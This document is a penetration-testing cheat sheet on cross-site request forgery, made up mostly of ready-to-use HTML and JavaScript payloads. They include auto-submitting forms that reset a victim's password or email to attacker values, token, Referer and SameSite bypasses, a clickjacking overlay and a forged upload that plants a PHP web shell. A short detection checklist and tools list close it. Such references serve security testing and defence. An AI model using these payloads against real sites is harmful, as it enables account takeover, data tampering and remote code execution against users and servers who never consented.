# Cross-Site Request Forgery (CSRF)

## Overview

CSRF forces an authenticated user's browser to send a forged request to a vulnerable web application, performing actions on behalf of the victim. The attack exploits the browser's automatic inclusion of credentials (cookies, basic auth) with every request to a domain.

## Prerequisites for CSRF

1. A relevant action exists (change password, transfer funds, update email)
2. Cookie-based session management (browser auto-sends cookies)
3. No unpredictable request parameters (no valid CSRF token)

## Basic CSRF Payloads

### GET-Based CSRF

```html
<!-- Image tag (silent) -->
<img src="https://target.com/api/change-email?email=attacker@evil.com" style="display:none">

<!-- Iframe -->
<iframe src="https://target.com/api/delete-account?confirm=true" style="display:none"></iframe>

<!-- Link (requires click) -->
<a href="https://target.com/api/change-role?user=victim&role=admin">Click here for a prize</a>

<!-- Script redirect -->
<script>window.location='https://target.com/api/change-email?email=attacker@evil.com'</script>
```

### POST-Based CSRF

```html
<!-- Auto-submitting form -->
<html>
<body onload="document.getElementById('csrf-form').submit();">
  <form id="csrf-form" action="https://target.com/api/change-password" method="POST">
    <input type="hidden" name="new_password" value="hacked123">
    <input type="hidden" name="confirm_password" value="hacked123">
  </form>
</body>
</html>
```

### PUT/DELETE via Form Override

```html
<!-- Method override -->
<form action="https://target.com/api/user/1" method="POST">
  <input type="hidden" name="_method" value="DELETE">
  <input type="submit" value="Submit">
</form>

<!-- X-HTTP-Method-Override (requires XMLHttpRequest) -->
```

## JSON-Based CSRF

### Plain Text Content Type

Some APIs accept JSON with `Content-Type: text/plain` (which doesn't trigger CORS preflight):

```html
<form action="https://target.com/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","padding":"' value='"}' type="hidden">
  <input type="submit" value="Submit">
</form>
<!-- Results in body: {"email":"attacker@evil.com","padding":"="}  -->
```

### Using Fetch (if CORS allows)

```html
<script>
fetch('https://target.com/api/update', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
</script>
```

### Flash-Based Content-Type Override (Legacy)

Using Flash or 307 redirect to set arbitrary Content-Type headers.

## CSRF Token Bypass

### Token Not Validated

```
# Try removing the token parameter entirely
# Try submitting an empty token value
csrf_token=
```

### Token Not Tied to Session

```
# Use your own valid CSRF token with the victim's session
# Get a token from your account, use it in the CSRF payload
```

### Token Validation Depends on Method

```
# If POST requires token, try GET
GET /api/change-email?email=attacker@evil.com HTTP/1.1

# If the token is only checked when present
# Remove the entire parameter (not just the value)
```

### Token Duplicated in Cookie

If the app sets a CSRF cookie and checks it matches a form parameter (double-submit), inject via a subdomain:

```html
<!-- If you can set cookies on a subdomain -->
<img src="https://subdomain.target.com/set-cookie?csrf=attacker-value" style="display:none">
<form action="https://target.com/api/update" method="POST">
  <input type="hidden" name="csrf" value="attacker-value">
</form>
```

### Referer-Based Protection Bypass

```
# If Referer header is checked
# Try removing Referer entirely
<meta name="referrer" content="no-referrer">

# If validation checks "contains target.com"
# Host payload on: https://attacker.com/target.com/csrf.html
# Or: https://target.com.attacker.com/csrf.html

# If validation checks Referer starts with target domain
# Use open redirect: https://target.com/redirect?url=https://attacker.com
```

## SameSite Cookie Bypass

### SameSite=Lax (Default in Modern Browsers)

Lax allows cookies on top-level GET navigations:

```html
<!-- GET-based CSRF still works with SameSite=Lax -->
<a href="https://target.com/api/change-email?email=attacker@evil.com">Click</a>

<!-- Or via window.open -->
<script>window.open('https://target.com/api/change-email?email=attacker@evil.com')</script>

<!-- Method override to turn GET into POST/PUT -->
GET /api/change-email?email=attacker@evil.com&_method=POST HTTP/1.1
```

### SameSite=Lax with 2-Minute Window

Chrome allows cross-site POST with cookies for 2 minutes after cookie is set (for SSO compatibility). Exploit OAuth flows that set new cookies.

### SameSite=None

Cookies are sent on all cross-site requests (requires `Secure` flag). Standard CSRF attacks work.

### Bypassing via Sibling Subdomain

SameSite is based on the "site" (eTLD+1), not the origin. XSS on `sub.target.com` can CSRF `app.target.com`:

```html
<!-- XSS on sub.target.com -->
<script>
fetch('https://app.target.com/api/update', {
  method: 'POST',
  credentials: 'include',
  body: 'email=attacker@evil.com'
});
</script>
```

## Clickjacking + CSRF

Combine CSRF with UI redressing when direct CSRF is prevented:

```html
<html>
<head><style>
  iframe {
    position: absolute;
    top: 0; left: 0;
    width: 500px; height: 500px;
    opacity: 0.0001;   /* Nearly invisible */
    z-index: 2;
  }
  .decoy {
    position: absolute;
    top: 185px; left: 100px;  /* Position over target button */
    z-index: 1;
  }
</style></head>
<body>
  <div class="decoy">
    <button>Click here to win a prize!</button>
  </div>
  <iframe src="https://target.com/settings/delete-account"></iframe>
</body>
</html>
```

Check for `X-Frame-Options` and `Content-Security-Policy: frame-ancestors` headers.

## File Upload CSRF

```html
<!-- Force file upload with predetermined content -->
<form action="https://target.com/api/upload" method="POST" enctype="multipart/form-data">
  <input type="hidden" name="file" value="malicious content">
  <input type="submit">
</form>

<!-- Using XMLHttpRequest for full control -->
<script>
var formData = new FormData();
var blob = new Blob(['<?php system($_GET["cmd"]); ?>'], {type: 'application/x-php'});
formData.append('file', blob, 'shell.php');

var xhr = new XMLHttpRequest();
xhr.open('POST', 'https://target.com/upload', true);
xhr.withCredentials = true;
xhr.send(formData);
</script>
```

## CSRF in WebSocket Handshake

WebSocket connections inherit cookies from the HTTP handshake:

```html
<script>
var ws = new WebSocket('wss://target.com/ws');
ws.onopen = function() {
  ws.send(JSON.stringify({action: 'delete_account'}));
};
</script>
```

## Detection Methodology

1. Identify state-changing actions (profile update, password change, fund transfer)
2. Check for CSRF tokens in forms and AJAX requests
3. Test if token is validated (remove it, use empty value, use another user's token)
4. Check SameSite cookie attribute (`None`, `Lax`, or `Strict`)
5. Check `X-Frame-Options` and CSP `frame-ancestors` for clickjacking potential
6. Test Referer/Origin header validation
7. Try method override (POST to GET) for SameSite=Lax bypass
8. Test JSON endpoints with `text/plain` content type
9. Check for CORS misconfigurations that enable cross-origin requests

## Tools

- **Burp Suite**: Generate CSRF PoC (right-click -> Engagement tools -> Generate CSRF PoC)
- **OWASP CSRFTester**: Automated CSRF testing
- **XSRFProbe**: CSRF audit and exploitation toolkit
